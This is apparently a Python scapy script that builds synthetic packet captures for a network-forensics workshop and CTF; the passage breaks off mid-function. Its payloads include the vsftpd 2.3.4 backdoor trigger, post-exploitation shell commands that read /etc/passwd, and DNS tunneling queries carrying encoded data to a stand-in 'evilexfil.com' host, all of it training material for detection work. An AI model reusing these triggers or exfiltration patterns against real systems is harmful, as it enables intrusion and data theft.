#!/usr/bin/env python3
"""
Complete PCAP Generator for Cybersecurity Workshop
Generates realistic network traffic for all workshop tasks and demos
"""

from scapy.all import *
from scapy.layers.http import HTTPRequest, HTTPResponse, HTTP
from scapy.layers.inet import IP, TCP, UDP, ICMP
from scapy.layers.dns import DNS, DNSQR, DNSRR
from scapy.layers.l2 import Ether, ARP
import random
import time
from datetime import datetime, timedelta

# Configuration
ATTACKER_IP = "192.168.1.100"
ATTACKER_MAC = "00:0c:29:3e:4f:5a"
TARGET_IP = "10.0.0.50"
TARGET_MAC = "00:0c:29:7b:8c:9d"
ROUTER_IP = "192.168.1.1"
ROUTER_MAC = "00:50:56:c0:00:08"
DNS_SERVER = "8.8.8.8"

# Initialize sequence and acknowledgment numbers
seq_num = random.randint(1000000, 9999999)
ack_num = 0

def get_timestamp(offset_seconds=0):
    """Generate timestamp for packets"""
    return time.time() + offset_seconds

def create_tcp_handshake(src_ip, dst_ip, src_port, dst_port, src_mac, dst_mac):
    """Create TCP three-way handshake"""
    global seq_num, ack_num
    
    packets = []
    
    # SYN
    seq_num = random.randint(1000000, 9999999)
    syn = Ether(src=src_mac, dst=dst_mac)/IP(src=src_ip, dst=dst_ip)/TCP(sport=src_port, dport=dst_port, flags='S', seq=seq_num)
    syn.time = get_timestamp()
    packets.append(syn)
    
    # SYN-ACK
    ack_num = seq_num + 1
    seq_num_server = random.randint(1000000, 9999999)
    syn_ack = Ether(src=dst_mac, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dst_port, dport=src_port, flags='SA', seq=seq_num_server, ack=ack_num)
    syn_ack.time = get_timestamp(0.05)
    packets.append(syn_ack)
    
    # ACK
    seq_num = ack_num
    ack_num = seq_num_server + 1
    ack = Ether(src=src_mac, dst=dst_mac)/IP(src=src_ip, dst=dst_ip)/TCP(sport=src_port, dport=dst_port, flags='A', seq=seq_num, ack=ack_num)
    ack.time = get_timestamp(0.08)
    packets.append(ack)
    
    return packets, seq_num, ack_num, seq_num_server

def create_tcp_close(src_ip, dst_ip, src_port, dst_port, src_mac, dst_mac, seq, ack):
    """Create TCP connection close"""
    packets = []
    
    # FIN-ACK from client
    fin = Ether(src=src_mac, dst=dst_mac)/IP(src=src_ip, dst=dst_ip)/TCP(sport=src_port, dport=dst_port, flags='FA', seq=seq, ack=ack)
    packets.append(fin)
    
    # ACK from server
    ack_pkt = Ether(src=dst_mac, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dst_port, dport=src_port, flags='A', seq=ack, ack=seq+1)
    packets.append(ack_pkt)
    
    # FIN-ACK from server
    fin_srv = Ether(src=dst_mac, dst=src_mac)/IP(src=dst_ip, dst=src_ip)/TCP(sport=dst_port, dport=src_port, flags='FA', seq=ack, ack=seq+1)
    packets.append(fin_srv)
    
    # ACK from client
    final_ack = Ether(src=src_mac, dst=dst_mac)/IP(src=src_ip, dst=dst_ip)/TCP(sport=src_port, dport=dst_port, flags='A', seq=seq+1, ack=ack+1)
    packets.append(final_ack)
    
    return packets

def create_dns_query_response(src_ip, domain, resolved_ip):
    """Create DNS query and response"""
    packets = []
    
    # DNS Query
    dns_query = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=src_ip, dst=DNS_SERVER)/UDP(sport=random.randint(49152, 65535), dport=53)/DNS(rd=1, qd=DNSQR(qname=domain))
    dns_query.time = get_timestamp()
    packets.append(dns_query)
    
    # DNS Response
    dns_response = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src=DNS_SERVER, dst=src_ip)/UDP(sport=53, dport=dns_query[UDP].sport)/DNS(
        id=dns_query[DNS].id,
        qr=1,
        aa=0,
        qd=DNSQR(qname=domain),
        an=DNSRR(rrname=domain, ttl=300, rdata=resolved_ip)
    )
    dns_response.time = get_timestamp(0.05)
    packets.append(dns_response)
    
    return packets

def generate_http_sample_pcap():
    """Generate http-sample.pcap for Demo 2"""
    print("[*] Generating http-sample.pcap...")
    packets = []
    base_time = time.time()
    
    # 1. DNS Query for login.example.com
    print("    [+] Adding DNS traffic")
    packets.extend(create_dns_query_response(ATTACKER_IP, "login.example.com", "93.184.216.34"))
    time.sleep(0.1)
    
    # 2. TCP Handshake for HTTP
    src_port = random.randint(49152, 65535)
    handshake, client_seq, client_ack, server_seq = create_tcp_handshake(
        ATTACKER_IP, "93.184.216.34", src_port, 80, ATTACKER_MAC, ROUTER_MAC
    )
    packets.extend(handshake)
    
    # 3. HTTP GET Request
    http_get = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst="93.184.216.34")/TCP(sport=src_port, dport=80, flags='PA', seq=client_seq, ack=client_ack)
    http_get_data = b"GET /login.php HTTP/1.1\r\nHost: login.example.com\r\nUser-Agent: Mozilla/5.0\r\nAccept: text/html\r\n\r\n"
    http_get = http_get/Raw(load=http_get_data)
    http_get.time = base_time + 0.15
    packets.append(http_get)
    client_seq += len(http_get_data)
    
    # 4. HTTP Response with login form
    http_response = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src="93.184.216.34", dst=ATTACKER_IP)/TCP(sport=80, dport=src_port, flags='PA', seq=client_ack, ack=client_seq)
    response_data = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 150\r\n\r\n<html><body><form method='POST' action='/login.php'><input name='username'><input name='password' type='password'></form></body></html>"
    http_response = http_response/Raw(load=response_data)
    http_response.time = base_time + 0.20
    packets.append(http_response)
    server_seq = client_ack + len(response_data)
    
    # 5. ACK from client
    ack_pkt = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst="93.184.216.34")/TCP(sport=src_port, dport=80, flags='A', seq=client_seq, ack=server_seq)
    ack_pkt.time = base_time + 0.22
    packets.append(ack_pkt)
    
    # 6. HTTP POST with credentials (PLAINTEXT!)
    print("    [+] Adding HTTP POST with credentials")
    http_post = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst="93.184.216.34")/TCP(sport=src_port, dport=80, flags='PA', seq=client_seq, ack=server_seq)
    post_data = b"POST /login.php HTTP/1.1\r\nHost: login.example.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 38\r\n\r\nusername=admin&password=SuperSecret123"
    http_post = http_post/Raw(load=post_data)
    http_post.time = base_time + 0.50
    packets.append(http_post)
    client_seq += len(post_data)
    
    # 7. HTTP Response to POST
    post_response = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src="93.184.216.34", dst=ATTACKER_IP)/TCP(sport=80, dport=src_port, flags='PA', seq=server_seq, ack=client_seq)
    post_resp_data = b"HTTP/1.1 302 Found\r\nLocation: /dashboard.php\r\nSet-Cookie: session=abc123xyz\r\n\r\n"
    post_response = post_response/Raw(load=post_resp_data)
    post_response.time = base_time + 0.55
    packets.append(post_response)
    
    # 8. Close connection
    packets.extend(create_tcp_close(ATTACKER_IP, "93.184.216.34", src_port, 80, ATTACKER_MAC, ROUTER_MAC, client_seq, server_seq + len(post_resp_data)))
    
    # 9. FTP Traffic with credentials
    print("    [+] Adding FTP traffic with credentials")
    ftp_port = random.randint(49152, 65535)
    ftp_handshake, ftp_cseq, ftp_cack, ftp_sseq = create_tcp_handshake(
        ATTACKER_IP, "192.168.1.50", ftp_port, 21, ATTACKER_MAC, "00:0c:29:aa:bb:cc"
    )
    packets.extend(ftp_handshake)
    
    # FTP Banner
    ftp_banner = Ether(src="00:0c:29:aa:bb:cc", dst=ATTACKER_MAC)/IP(src="192.168.1.50", dst=ATTACKER_IP)/TCP(sport=21, dport=ftp_port, flags='PA', seq=ftp_sseq, ack=ftp_cseq)
    ftp_banner = ftp_banner/Raw(load=b"220 (vsFTPd 2.3.4)\r\n")
    ftp_banner.time = base_time + 1.0
    packets.append(ftp_banner)
    ftp_sseq += 20
    
    # FTP USER command
    ftp_user = Ether(src=ATTACKER_MAC, dst="00:0c:29:aa:bb:cc")/IP(src=ATTACKER_IP, dst="192.168.1.50")/TCP(sport=ftp_port, dport=21, flags='PA', seq=ftp_cseq, ack=ftp_sseq)
    ftp_user = ftp_user/Raw(load=b"USER ftpuser\r\n")
    ftp_user.time = base_time + 1.1
    packets.append(ftp_user)
    ftp_cseq += 14
    
    # FTP PASS response request
    ftp_pass_req = Ether(src="00:0c:29:aa:bb:cc", dst=ATTACKER_MAC)/IP(src="192.168.1.50", dst=ATTACKER_IP)/TCP(sport=21, dport=ftp_port, flags='PA', seq=ftp_sseq, ack=ftp_cseq)
    ftp_pass_req = ftp_pass_req/Raw(load=b"331 Please specify the password.\r\n")
    ftp_pass_req.time = base_time + 1.15
    packets.append(ftp_pass_req)
    ftp_sseq += 34
    
    # FTP PASS command (PLAINTEXT PASSWORD!)
    ftp_pass = Ether(src=ATTACKER_MAC, dst="00:0c:29:aa:bb:cc")/IP(src=ATTACKER_IP, dst="192.168.1.50")/TCP(sport=ftp_port, dport=21, flags='PA', seq=ftp_cseq, ack=ftp_sseq)
    ftp_pass = ftp_pass/Raw(load=b"PASS FTPpassword456\r\n")
    ftp_pass.time = base_time + 1.2
    packets.append(ftp_pass)
    ftp_cseq += 21
    
    # FTP Login success
    ftp_success = Ether(src="00:0c:29:aa:bb:cc", dst=ATTACKER_MAC)/IP(src="192.168.1.50", dst=ATTACKER_IP)/TCP(sport=21, dport=ftp_port, flags='PA', seq=ftp_sseq, ack=ftp_cseq)
    ftp_success = ftp_success/Raw(load=b"230 Login successful.\r\n")
    ftp_success.time = base_time + 1.25
    packets.append(ftp_success)
    
    # 10. More DNS queries
    print("    [+] Adding additional DNS queries")
    domains = [
        ("api.example.com", "203.0.113.42"),
        ("cdn.example.com", "198.51.100.15"),
        ("malicious-looking-domain-with-very-long-name-for-dns-tunneling-detection.evil.com", "192.0.2.99")
    ]
    for domain, ip in domains:
        time.sleep(0.05)
        packets.extend(create_dns_query_response(ATTACKER_IP, domain, ip))
    
    # 11. HTTPS traffic (just handshake, encrypted data)
    print("    [+] Adding HTTPS traffic")
    https_port = random.randint(49152, 65535)
    https_handshake, https_cseq, https_cack, https_sseq = create_tcp_handshake(
        ATTACKER_IP, "172.217.16.46", https_port, 443, ATTACKER_MAC, ROUTER_MAC
    )
    packets.extend(https_handshake)
    
    # TLS Client Hello (simplified)
    tls_hello = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst="172.217.16.46")/TCP(sport=https_port, dport=443, flags='PA', seq=https_cseq, ack=https_cack)
    tls_hello = tls_hello/Raw(load=b"\x16\x03\x01\x00\xc8" + b"\x00"*195)  # TLS handshake
    tls_hello.time = base_time + 2.0
    packets.append(tls_hello)
    
    # Save PCAP
    wrpcap("http-sample.pcap", packets)
    print(f"[✓] Generated http-sample.pcap with {len(packets)} packets")

def generate_compromise_pcap():
    """Generate compromise.pcap for CTF Challenge"""
    print("\n[*] Generating compromise.pcap (CTF Challenge)...")
    packets = []
    base_time = time.time()
    
    # Timeline:
    # 1. Port scan (Nmap)
    # 2. FTP exploitation (vsftpd 2.3.4 backdoor)
    # 3. Post-exploitation commands
    # 4. Data exfiltration
    
    print("    [+] Adding reconnaissance phase (port scan)")
    # Nmap SYN scan on multiple ports
    scan_ports = [21, 22, 23, 25, 80, 110, 139, 143, 443, 445, 3306, 3389, 8080]
    for i, port in enumerate(scan_ports):
        # SYN packet
        syn = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=random.randint(50000, 60000), dport=port, flags='S', seq=random.randint(1000000, 9999999))
        syn.time = base_time + (i * 0.01)
        packets.append(syn)
        
        # SYN-ACK for open ports (21, 22, 80, 3306)
        if port in [21, 22, 80, 3306]:
            syn_ack = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=port, dport=syn[TCP].sport, flags='SA', seq=random.randint(1000000, 9999999), ack=syn[TCP].seq+1)
            syn_ack.time = base_time + (i * 0.01) + 0.005
            packets.append(syn_ack)
            
            # RST to close (Nmap behavior)
            rst = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=syn[TCP].sport, dport=port, flags='R', seq=syn[TCP].seq+1)
            rst.time = base_time + (i * 0.01) + 0.008
            packets.append(rst)
        else:
            # RST for closed ports
            rst = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=port, dport=syn[TCP].sport, flags='RA', seq=0, ack=syn[TCP].seq+1)
            rst.time = base_time + (i * 0.01) + 0.005
            packets.append(rst)
    
    # Version detection on FTP
    print("    [+] Adding service enumeration (FTP banner grab)")
    ftp_port = random.randint(50000, 60000)
    ftp_handshake, ftp_cseq, ftp_cack, ftp_sseq = create_tcp_handshake(
        ATTACKER_IP, TARGET_IP, ftp_port, 21, ATTACKER_MAC, TARGET_MAC
    )
    for pkt in ftp_handshake:
        pkt.time = base_time + 0.5
        packets.append(pkt)
    
    # FTP Banner revealing version
    ftp_banner = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=21, dport=ftp_port, flags='PA', seq=ftp_sseq, ack=ftp_cseq)
    ftp_banner = ftp_banner/Raw(load=b"220 (vsFTPd 2.3.4)\r\n")
    ftp_banner.time = base_time + 0.55
    packets.append(ftp_banner)
    ftp_sseq += 20
    
    # ACK
    ack = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=ftp_port, dport=21, flags='A', seq=ftp_cseq, ack=ftp_sseq)
    ack.time = base_time + 0.56
    packets.append(ack)
    
    # Close this connection
    close_pkts = create_tcp_close(ATTACKER_IP, TARGET_IP, ftp_port, 21, ATTACKER_MAC, TARGET_MAC, ftp_cseq, ftp_sseq)
    for i, pkt in enumerate(close_pkts):
        pkt.time = base_time + 0.6 + (i * 0.01)
        packets.append(pkt)
    
    # Exploitation phase
    print("    [+] Adding exploitation phase (vsftpd backdoor trigger)")
    time.sleep(0.1)
    exploit_port = random.randint(50000, 60000)
    exploit_handshake, exp_cseq, exp_cack, exp_sseq = create_tcp_handshake(
        ATTACKER_IP, TARGET_IP, exploit_port, 21, ATTACKER_MAC, TARGET_MAC
    )
    for pkt in exploit_handshake:
        pkt.time = base_time + 1.0
        packets.append(pkt)
    
    # Banner
    banner2 = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=21, dport=exploit_port, flags='PA', seq=exp_sseq, ack=exp_cseq)
    banner2 = banner2/Raw(load=b"220 (vsFTPd 2.3.4)\r\n")
    banner2.time = base_time + 1.05
    packets.append(banner2)
    exp_sseq += 20
    
    # Malicious USER command (triggers backdoor)
    exploit_user = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=exploit_port, dport=21, flags='PA', seq=exp_cseq, ack=exp_sseq)
    exploit_user = exploit_user/Raw(load=b"USER backdoored:)\r\n")
    exploit_user.time = base_time + 1.1
    packets.append(exploit_user)
    exp_cseq += 19
    
    # Server response
    resp = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=21, dport=exploit_port, flags='PA', seq=exp_sseq, ack=exp_cseq)
    resp = resp/Raw(load=b"331 Please specify the password.\r\n")
    resp.time = base_time + 1.15
    packets.append(resp)
    exp_sseq += 34
    
    # Trigger PASS (completes backdoor activation)
    exploit_pass = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=exploit_port, dport=21, flags='PA', seq=exp_cseq, ack=exp_sseq)
    exploit_pass = exploit_pass/Raw(load=b"PASS trigger\r\n")
    exploit_pass.time = base_time + 1.2
    packets.append(exploit_pass)
    
    # Backdoor opens on port 6200
    print("    [+] Adding backdoor shell connection (port 6200)")
    shell_port = random.randint(50000, 60000)
    shell_handshake, shell_cseq, shell_cack, shell_sseq = create_tcp_handshake(
        ATTACKER_IP, TARGET_IP, shell_port, 6200, ATTACKER_MAC, TARGET_MAC
    )
    for pkt in shell_handshake:
        pkt.time = base_time + 1.5
        packets.append(pkt)
    
    # Post-exploitation commands
    print("    [+] Adding post-exploitation commands")
    commands = [
        b"whoami\n",
        b"id\n",
        b"uname -a\n",
        b"cat /etc/passwd\n",
        b"ls -la /root\n",
        b"cat /root/flag.txt\n",
        b"netstat -an\n",
        b"ps aux\n"
    ]
    
    cmd_responses = [
        b"root\n",
        b"uid=0(root) gid=0(root) groups=0(root)\n",
        b"Linux vulnerable 4.15.0-72-generic #81-Ubuntu SMP x86_64 GNU/Linux\n",
        b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\n...[truncated]...\n",
        b"total 32\ndrwx------  4 root root 4096 Oct 22 14:30 .\ndrwxr-xr-x 23 root root 4096 Oct 20 09:15 ..\n-rw-------  1 root root  220 Oct 15 12:00 .bash_history\n-rw-r--r--  1 root root   35 Oct 22 14:30 flag.txt\n",
        b"FLAG{vsftpd_backdoor_pwned_2024}\n",
        b"Active Internet connections (servers and established)\nProto Recv-Q Send-Q Local Address Foreign Address State\ntcp 0 0 0.0.0.0:21 0.0.0.0:* LISTEN\ntcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN\n",
        b"USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\nroot         1  0.0  0.4 159900  9012 ?        Ss   09:15   0:03 /sbin/init\n"
    ]
    
    for i, (cmd, resp) in enumerate(zip(commands, cmd_responses)):
        # Command from attacker
        cmd_pkt = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=shell_port, dport=6200, flags='PA', seq=shell_cseq, ack=shell_sseq)
        cmd_pkt = cmd_pkt/Raw(load=cmd)
        cmd_pkt.time = base_time + 2.0 + (i * 0.3)
        packets.append(cmd_pkt)
        shell_cseq += len(cmd)
        
        # Response from server
        resp_pkt = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=6200, dport=shell_port, flags='PA', seq=shell_sseq, ack=shell_cseq)
        resp_pkt = resp_pkt/Raw(load=resp)
        resp_pkt.time = base_time + 2.05 + (i * 0.3)
        packets.append(resp_pkt)
        shell_sseq += len(resp)
        
        # ACK
        ack_pkt = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=shell_port, dport=6200, flags='A', seq=shell_cseq, ack=shell_sseq)
        ack_pkt.time = base_time + 2.06 + (i * 0.3)
        packets.append(ack_pkt)
    
    # Data exfiltration (simulated file transfer)
    print("    [+] Adding data exfiltration")
    exfil_data = b"SENSITIVE_DATA:" + b"A" * 5000  # Large data transfer
    exfil_pkt = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=6200, dport=shell_port, flags='PA', seq=shell_sseq, ack=shell_cseq)
    exfil_pkt = exfil_pkt/Raw(load=exfil_data)
    exfil_pkt.time = base_time + 5.0
    packets.append(exfil_pkt)
    shell_sseq += len(exfil_data)
    
    # ACK the exfiltration
    exfil_ack = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=shell_port, dport=6200, flags='A', seq=shell_cseq, ack=shell_sseq)
    exfil_ack.time = base_time + 5.05
    packets.append(exfil_ack)
    
    # Close shell connection
    close_shell = create_tcp_close(ATTACKER_IP, TARGET_IP, shell_port, 6200, ATTACKER_MAC, TARGET_MAC, shell_cseq, shell_sseq)
    for i, pkt in enumerate(close_shell):
        pkt.time = base_time + 6.0 + (i * 0.01)
        packets.append(pkt)
    
    # Save PCAP
    wrpcap("compromise.pcap", packets)
    print(f"[✓] Generated compromise.pcap with {len(packets)} packets")

def generate_normal_traffic_pcap():
    """Generate normal-traffic.pcap for baseline comparison"""
    print("\n[*] Generating normal-traffic.pcap...")
    packets = []
    base_time = time.time()
    
    # Normal web browsing
    print("    [+] Adding normal web browsing traffic")
    websites = [
        ("www.google.com", "142.250.185.46"),
        ("www.github.com", "140.82.121.4"),
        ("www.stackoverflow.com", "151.101.193.69")
    ]
    
    for idx, (domain, ip) in enumerate(websites):
        offset = idx * 2.0
        
        # DNS lookup
        packets.extend(create_dns_query_response(ATTACKER_IP, domain, ip))
        
        # HTTPS connection
        https_port = random.randint(49152, 65535)
        handshake, cseq, cack, sseq = create_tcp_handshake(
            ATTACKER_IP, ip, https_port, 443, ATTACKER_MAC, ROUTER_MAC
        )
        for pkt in handshake:
            pkt.time = base_time + offset + 0.1
            packets.append(pkt)
        
        # TLS handshake
        tls_client_hello = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst=ip)/TCP(sport=https_port, dport=443, flags='PA', seq=cseq, ack=cack)
        tls_client_hello = tls_client_hello/Raw(load=b"\x16\x03\x01\x00\xc8" + b"\x00"*195)
        tls_client_hello.time = base_time + offset + 0.15
        packets.append(tls_client_hello)
        cseq += 200
        
        # TLS server hello
        tls_server_hello = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src=ip, dst=ATTACKER_IP)/TCP(sport=443, dport=https_port, flags='PA', seq=cack, ack=cseq)
        tls_server_hello = tls_server_hello/Raw(load=b"\x16\x03\x03\x00\x50" + b"\x00"*75)
        tls_server_hello.time = base_time + offset + 0.20
        packets.append(tls_server_hello)
        sseq = cack + 80
        
        # Encrypted data exchange (multiple packets)
        for i in range(5):
            data_pkt = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src=ip, dst=ATTACKER_IP)/TCP(sport=443, dport=https_port, flags='PA', seq=sseq, ack=cseq)
            data_pkt = data_pkt/Raw(load=b"\x17\x03\x03\x04\x00" + bytes([random.randint(0, 255) for _ in range(1024)]))
            data_pkt.time = base_time + offset + 0.3 + (i * 0.1)
            packets.append(data_pkt)
            sseq += 1029
            
            # ACK
            ack_pkt = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst=ip)/TCP(sport=https_port, dport=443, flags='A', seq=cseq, ack=sseq)
            ack_pkt.time = base_time + offset + 0.31 + (i * 0.1)
            packets.append(ack_pkt)
    
    # SSH connection (normal)
    print("    [+] Adding SSH traffic")
    ssh_server = "192.168.1.25"
    ssh_port = random.randint(49152, 65535)
    ssh_handshake, ssh_cseq, ssh_cack, ssh_sseq = create_tcp_handshake(
        ATTACKER_IP, ssh_server, ssh_port, 22, ATTACKER_MAC, "00:0c:29:11:22:33"
    )
    for pkt in ssh_handshake:
        pkt.time = base_time + 8.0
        packets.append(pkt)
    
    # SSH banner
    ssh_banner = Ether(src="00:0c:29:11:22:33", dst=ATTACKER_MAC)/IP(src=ssh_server, dst=ATTACKER_IP)/TCP(sport=22, dport=ssh_port, flags='PA', seq=ssh_sseq, ack=ssh_cseq)
    ssh_banner = ssh_banner/Raw(load=b"SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5\r\n")
    ssh_banner.time = base_time + 8.05
    packets.append(ssh_banner)
    ssh_sseq += 41
    
    # SSH key exchange (encrypted)
    for i in range(3):
        ssh_data = Ether(src=ATTACKER_MAC, dst="00:0c:29:11:22:33")/IP(src=ATTACKER_IP, dst=ssh_server)/TCP(sport=ssh_port, dport=22, flags='PA', seq=ssh_cseq, ack=ssh_sseq)
        ssh_data = ssh_data/Raw(load=bytes([random.randint(0, 255) for _ in range(500)]))
        ssh_data.time = base_time + 8.1 + (i * 0.2)
        packets.append(ssh_data)
        ssh_cseq += 500
    
    # DNS queries (normal)
    print("    [+] Adding normal DNS queries")
    normal_domains = [
        ("mail.google.com", "172.217.14.165"),
        ("api.github.com", "140.82.121.6"),
        ("cdn.jsdelivr.net", "151.101.1.229"),
        ("fonts.googleapis.com", "172.217.16.10")
    ]
    
    for idx, (domain, ip) in enumerate(normal_domains):
        time.sleep(0.01)
        dns_pkts = create_dns_query_response(ATTACKER_IP, domain, ip)
        for pkt in dns_pkts:
            pkt.time = base_time + 10.0 + (idx * 0.5)
            packets.append(pkt)
    
    # ICMP ping (network diagnostics)
    print("    [+] Adding ICMP traffic")
    for i in range(4):
        ping = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst="8.8.8.8")/ICMP(type=8, id=random.randint(1, 65535), seq=i)
        ping.time = base_time + 12.0 + (i * 1.0)
        packets.append(ping)
        
        pong = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src="8.8.8.8", dst=ATTACKER_IP)/ICMP(type=0, id=ping[ICMP].id, seq=i)
        pong.time = base_time + 12.05 + (i * 1.0)
        packets.append(pong)
    
    # ARP traffic
    print("    [+] Adding ARP traffic")
    arp_req = Ether(src=ATTACKER_MAC, dst="ff:ff:ff:ff:ff:ff")/ARP(op=1, psrc=ATTACKER_IP, pdst=ROUTER_IP, hwsrc=ATTACKER_MAC)
    arp_req.time = base_time + 15.0
    packets.append(arp_req)
    
    arp_reply = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/ARP(op=2, psrc=ROUTER_IP, pdst=ATTACKER_IP, hwsrc=ROUTER_MAC, hwdst=ATTACKER_MAC)
    arp_reply.time = base_time + 15.001
    packets.append(arp_reply)
    
    # Save PCAP
    wrpcap("normal-traffic.pcap", packets)
    print(f"[✓] Generated normal-traffic.pcap with {len(packets)} packets")

def generate_tcp_handshake_demo():
    """Generate simple TCP handshake for demonstration"""
    print("\n[*] Generating tcp-handshake-demo.pcap...")
    packets = []
    
    src_port = 54321
    dst_port = 80
    
    handshake, _, _, _ = create_tcp_handshake(
        ATTACKER_IP, "93.184.216.34", src_port, dst_port, ATTACKER_MAC, ROUTER_MAC
    )
    packets.extend(handshake)
    
    wrpcap("tcp-handshake-demo.pcap", packets)
    print(f"[✓] Generated tcp-handshake-demo.pcap with {len(packets)} packets")

def generate_port_scan_pcap():
    """Generate port scan example for TShark anomaly detection"""
    print("\n[*] Generating port-scan.pcap...")
    packets = []
    base_time = time.time()
    
    print("    [+] Adding aggressive port scan")
    # Attacker scans 100 ports rapidly
    for i in range(100):
        port = 1000 + i
        src_port = random.randint(50000, 60000)
        
        syn = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=src_port, dport=port, flags='S', seq=random.randint(1000000, 9999999))
        syn.time = base_time + (i * 0.001)  # Very fast scan
        packets.append(syn)
        
        # Most ports closed
        if port not in [1080, 1433, 3306]:
            rst = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=port, dport=src_port, flags='RA', seq=0, ack=syn[TCP].seq+1)
            rst.time = base_time + (i * 0.001) + 0.005
            packets.append(rst)
        else:
            # Open port
            syn_ack = Ether(src=TARGET_MAC, dst=ATTACKER_MAC)/IP(src=TARGET_IP, dst=ATTACKER_IP)/TCP(sport=port, dport=src_port, flags='SA', seq=random.randint(1000000, 9999999), ack=syn[TCP].seq+1)
            syn_ack.time = base_time + (i * 0.001) + 0.005
            packets.append(syn_ack)
            
            rst = Ether(src=ATTACKER_MAC, dst=TARGET_MAC)/IP(src=ATTACKER_IP, dst=TARGET_IP)/TCP(sport=src_port, dport=port, flags='R', seq=syn[TCP].seq+1)
            rst.time = base_time + (i * 0.001) + 0.008
            packets.append(rst)
    
    wrpcap("port-scan.pcap", packets)
    print(f"[✓] Generated port-scan.pcap with {len(packets)} packets")

def generate_dns_tunneling_pcap():
    """Generate DNS tunneling example for anomaly detection"""
    print("\n[*] Generating dns-tunneling.pcap...")
    packets = []
    base_time = time.time()
    
    print("    [+] Adding normal DNS queries")
    # Normal queries first
    normal = [
        "google.com",
        "facebook.com",
        "twitter.com"
    ]
    
    for idx, domain in enumerate(normal):
        dns_pkts = create_dns_query_response(ATTACKER_IP, domain, f"93.184.{idx}.{idx}")
        for pkt in dns_pkts:
            pkt.time = base_time + idx
            packets.append(pkt)
    
    print("    [+] Adding suspicious DNS queries (potential tunneling)")
    # Suspicious long queries (DNS tunneling)
    tunneling_data = [
        "aGVsbG93b3JsZHRoaXNpc2RhdGFleGZpbHRyYXRpb24",
        "bG9uZ2Jhc2U2NGVuY29kZWRkYXRhaGVyZWZvcnR1bm5lbA",
        "bW9yZWRhdGFiZWluZ3NlbnR0aHJvdWdoZG5zcXVlcmllcw"
    ]
    
    for idx, data in enumerate(tunneling_data):
        subdomain = data + ".evilexfil.com"
        
        dns_query = Ether(src=ATTACKER_MAC, dst=ROUTER_MAC)/IP(src=ATTACKER_IP, dst=DNS_SERVER)/UDP(sport=random.randint(49152, 65535), dport=53)/DNS(rd=1, qd=DNSQR(qname=subdomain))
        dns_query.time = base_time + 5.0 + (idx * 0.1)
        packets.append(dns_query)
        
        dns_response = Ether(src=ROUTER_MAC, dst=ATTACKER_MAC)/IP(src=DNS_SERVER, dst=ATTACKER_IP)/UDP(sport=53, dport=dns_query[UDP].sport)/DNS(
            id=dns_query[DNS].id,
            qr=1,
            qd=DNSQR(qname=subdomain),
            an=DNSRR(rrname=subdomain, ttl=300, rdata="192.0.2.1")
        )
        dns_response.time = base_time + 5.05 + (idx * 0.1)
